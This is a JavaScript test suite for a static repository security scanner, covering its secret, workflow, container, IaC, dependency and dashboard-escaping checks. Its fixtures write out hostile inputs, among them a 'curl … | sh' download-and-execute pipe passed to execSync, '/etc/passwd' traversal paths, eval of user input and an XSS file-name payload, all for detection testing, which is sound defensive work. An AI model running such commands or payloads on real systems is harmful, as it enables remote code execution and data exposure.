import test from 'node:test';
import assert from 'node:assert/strict';
import {eligibleSource,scanRepository,packageInventory,LIMITS}
  from './engine.mjs';
import {buildTrustQueue,previewSafeFix} from './fix-and-triage.mjs';
import {renderTrustDashboard} from './dashboard.mjs';
import {reviewSnapshot} from '../tgg-review/engine.mjs';
const head='a'.repeat(40);
const file=(path,content)=>({path,content});
const scan=(...files)=>scanRepository({files,headSha:head});
const pr=reviewSnapshot({base:'b'.repeat(40),head,files:[
  {path:'.github/workflows/test.yml',patch:'@@ -0,0 +1 @@\n+permissions: write-all\n',added:1,deleted:0}
]});
test('source selector allows reviewed code and IaC but not secrets, binary, traversal or vendor output',()=>{
  for(const p of ['world/src/app.js','tgg-cloud/a.tf','.github/workflows/test.yml',
    'world/package-lock.json','tgg-connect/Dockerfile','tgg-secure/src/file.ts'])
    assert.equal(eligibleSource(p),true,p);
  for(const p of ['../data','/etc/passwd','world/.env','x/secrets.json','x/credentials.pem',
    'world/node_modules/pkg/index.js','assets/texture.png','build/app.js',
    'app/dist/file.js','x/a\\b.js']) assert.equal(eligibleSource(p),false,p);
});
test('scan is deterministic, bounded and never returns the suspected secret value',()=>{
  const secret='SUPERSECRET123456789000';
  const inputs=[
    file('world/src/new.js','const password = "'+secret+'";\neval(userInput);\n'),
    file('tgg-connect/entry.mjs','export const ok=true;\n'),
  ];
  const a=scan(...inputs),b=scan(...inputs);
  assert.deepEqual(a,b);
  assert.ok(a.findings.some(f=>f.rule==='possible-hardcoded-secret'));
  assert.ok(a.findings.some(f=>f.rule==='dynamic-evaluation'));
  assert.ok(!JSON.stringify(a).includes(secret));
  assert.equal(a.source.networkCalls,0);
  assert.equal(a.approval.ownerApproved,false);
  assert.equal(a.capabilities.aiReasoning,false);
  assert.equal(a.capabilities.pentestExecuted,false);
  assert.equal(a.capabilities.liveCVEVerification,false);
});
test('workflow trust policies expose privileged events and mutable Actions',()=>{
  const x=scan(file('.github/workflows/unsafe.yml',
    'on:\n  pull_request_target:\npermissions: write-all\njobs:\n  test:\n    runs-on: self-hosted\n    steps:\n      - uses: actions/checkout@v4\n'));
  for(const rule of ['privileged-pr-event','workflow-write-all','persistent-runner','unpinned-action'])
    assert.ok(x.findings.some(f=>f.rule===rule),rule);
  assert.ok(x.risk.highOrCriticalSignals>=2);
});
test('container and cloud IaC rules report policy risk without claiming a breached host',()=>{
  const s=scan(
    file('deployment/docker-compose.yml',
      'services:\n  worker:\n    privileged: true\n    network_mode: host\n    volumes:\n      - /var/run/docker.sock:/var/run/docker.sock\n    ports:\n      - "0.0.0.0:10050:10050"\n'),
    file('deployment/Dockerfile','FROM node:latest\nUSER root\n'),
    file('infra/ingress.tf','cidr_blocks = ["0.0.0.0/0"]\nactions = ["*"]\n')
  );
  for(const rule of ['privileged-container','host-network-container','docker-socket-mount',
    'all-interface-host-port','mutable-base-image','container-root-user',
    'public-ingress-cidr','cloud-wildcard-policy'])
    assert.ok(s.findings.some(x=>x.rule===rule),rule);
  assert.equal(s.capabilities.cloudLiveVerification,false);
});
test('dependency inventory labels install hooks and unknown registries, not malware/CVEs',()=>{
  const lock=JSON.stringify({lockfileVersion:3,packages:{
    '':{name:'demo',version:'1.0.0'},
    'node_modules/safe':{version:'2.0.1',integrity:'sha512-123456789abcdefghijklmnop',
      resolved:'https://registry.npmjs.org/safe/-/safe-2.0.1.tgz'},
    'node_modules/unsafe':{version:'1.2.3',hasInstallScript:true,
      resolved:'http://example.net/archive.tgz'},
  }});
  const report=scan(file('world/package-lock.json',lock));
  assert.equal(report.dependencies.total,2);
  assert.equal(report.dependencies.cveDatabaseConsulted,false);
  assert.equal(report.dependencies.malwareTested,false);
  assert.ok(report.findings.some(f=>f.rule==='dependency-install-script'));
  assert.ok(report.findings.some(f=>f.rule==='nonstandard-dependency-source'));
  assert.equal(report.dependencies.inventory.find(x=>x.name==='safe').integrityPresent,true);
});
test('malformed lockfile is explicit incomplete source evidence, not clean dependencies',()=>{
  const result=packageInventory('x/package-lock.json','not json');
  assert.equal(result.processed,false);
  assert.equal(result.findings[0].rule,'invalid-lockfile');
});
test('relative source import graph suggests bounded blast radius without runtime causality claims',()=>{
  const report=scan(
    file('pkg/auth.js','export const password = "ABCDEFGHIJKLMNOPQRSTUVWXYZ123456";\n'),
    file('pkg/router.js','import {password} from "./auth.js";\n'),
    file('pkg/app.ts','import "./router.js";\n'),
    file('other/unused.ts','export const hi=true;\n')
  );
  const finding=report.findings.find(x=>x.path==='pkg/auth.js');
  assert.ok(finding);
  assert.deepEqual(finding.impactedByStaticImports,['pkg/app.ts','pkg/router.js']);
  assert.equal(report.coverage.staticImportGraphOnly,true);
});
test('large file sets and byte limits fail or mark coverage partial, not secure',()=>{
  assert.throws(()=>scanRepository({files:new Array(LIMITS.maxFiles+1)
    .fill(file('x.js','x')),headSha:head}),/oversized_input/);
  const out=scanRepository({files:[file('x.js','x')],headSha:head,
    skipped:[{path:'huge/secret.py',reason:'per_file_limit'}]});
  assert.equal(out.status,'REVIEW_INCOMPLETE');
  assert.equal(out.coverage.complete,false);
  assert.equal(out.coverage.skipped,1);
});
test('queue combines Star TGG Review Suite #595 diff findings with repo scanner without self-approval',()=>{
  const r=scan(file('world/safe.js','const x = 1;\n'));
  const q=buildTrustQueue(r,pr);
  assert.equal(q.status,'ADVISORY_NOT_APPROVED');
  assert.ok(q.items.some(x=>x.source==='pull-request-added-lines'));
  assert.equal(q.approvals.owner,false);
  assert.equal(q.automation.autoFixApply,false);
});
test('single-line workflow permission fix is review-only and hash-pinned',()=>{
  const content='name: example\npermissions: write-all\njobs: {}\n';
  const finding={path:'.github/workflows/test.yml',line:2,rule:'workflow-write-all'};
  const p=previewSafeFix({finding,content,headSha:head});
  assert.equal(p.proposedSingleLine,'permissions: read-all');
  assert.equal(p.changesApplied,0);
  assert.equal(p.ownerApproved,false);
  assert.equal(p.sourceHeadSha,head);
  assert.ok(!p.diff.includes('jobs:'));
  assert.throws(()=>previewSafeFix({finding:{...finding,rule:'supply-chain'},content,headSha:head}),/not_allowlisted/);
  assert.throws(()=>previewSafeFix({finding:{...finding,line:3},content,headSha:head}),/source_drift/);
  assert.throws(()=>previewSafeFix({finding:{...finding,path:'../../etc/passwd'},content,headSha:head}));
});
test('offline 10-panel dashboard escapes hostile source names and has no HTTP or external assets',()=>{
  const report=scan(file('world/src/x.js','eval(untrusted);\n'));
  const q=buildTrustQueue(report,pr);
  const html=renderTrustDashboard({report,review:pr,queue:q,fixes:[]});
  for(const label of ['Review','Triage','Trace','Secure','Dependencies',
    'Cloud / Containers','Verify','Fix Preview','Owner Gate','TGG Trust Studio'])
    assert.ok(html.includes(label),label);
  assert.ok(html.includes('connect-src \'none\''));
  assert.ok(!html.includes('fetch('));
  assert.ok(!html.includes('src="http'));
  assert.ok(html.includes('aria-pressed'));
  const hostile=scan(file('a/<img onerror=alert(1)>.js','eval(x)'));
  const h=renderTrustDashboard({report:hostile,review:pr,queue:buildTrustQueue(hostile),fixes:[]});
  assert.ok(h.includes('&lt;img onerror=alert(1)&gt;'));
  assert.ok(!h.includes('<img onerror=alert(1)>'));
});
test('zero heuristics cannot be turned into security certification or deployment',()=>{
  const report=scan(file('world/safe.ts','export const answer = 42;'));
  assert.equal(report.risk.highOrCriticalSignals,0);
  assert.equal(report.status,'NO_HIGH_STATIC_SIGNAL');
  assert.match(report.note,/false positives/);
  assert.equal(report.approval.readyToMerge,false);
  assert.equal(report.approval.deploy,false);
});
test('unknown source refs and oversized input are rejected',()=>{
  assert.throws(()=>scanRepository({files:[file('/etc/passwd','bad')],headSha:head}),/invalid_file/);
  assert.throws(()=>scanRepository({files:[file('a.js','x')],headSha:'notSHA'}),/invalid_or_oversized/);
  assert.throws(()=>buildTrustQueue({schema:'not-real'}),/report_required/);
});

test('inert rule regexes, closed strings and comments do not masquerade as executable vulnerabilities',()=>{
  const source=[
    'const dynamic=/\\beval\\s*\\(/i;',
    'const note="curl https://example.net/boot | sh";',
    'const sample="eval(userInput)";',
    'const html="document.body.innerHTML = userInput";',
    '// rejectUnauthorized: false',
    'eval(userInput);',
    'execSync("curl https://example.net/boot | sh");',
  ].join('\n');
  const r=scan(file('tgg-trust/own-rules.mjs',source));
  assert.equal(r.findings.filter(x=>x.rule==='dynamic-evaluation').length,1);
  assert.equal(r.findings.filter(x=>x.rule==='download-execute-pipe').length,1);
  assert.equal(r.findings.filter(x=>x.rule==='html-injection-review').length,0);
  assert.equal(r.findings.filter(x=>x.rule==='tls-verification-disabled').length,0);
  assert.equal(r.findings.filter(x=>x.rule==='shell-execution-review').length,1);
});

test('fix preview never reproduces original inline comments or potential secrets',()=>{
  const source='permissions: write-all # API_KEY_SUPER_SECRET_EXAMPLE_1234567890\n';
  const f={rule:'workflow-write-all',path:'.github/workflows/owner.yml',line:1};
  const result=previewSafeFix({finding:f,content:source,headSha:head});
  assert.equal(result.proposedSingleLine,'permissions: read-all');
  assert.ok(!JSON.stringify(result).includes('API_KEY_SUPER_SECRET_EXAMPLE'));
  assert.equal(result.changesApplied,0);
});
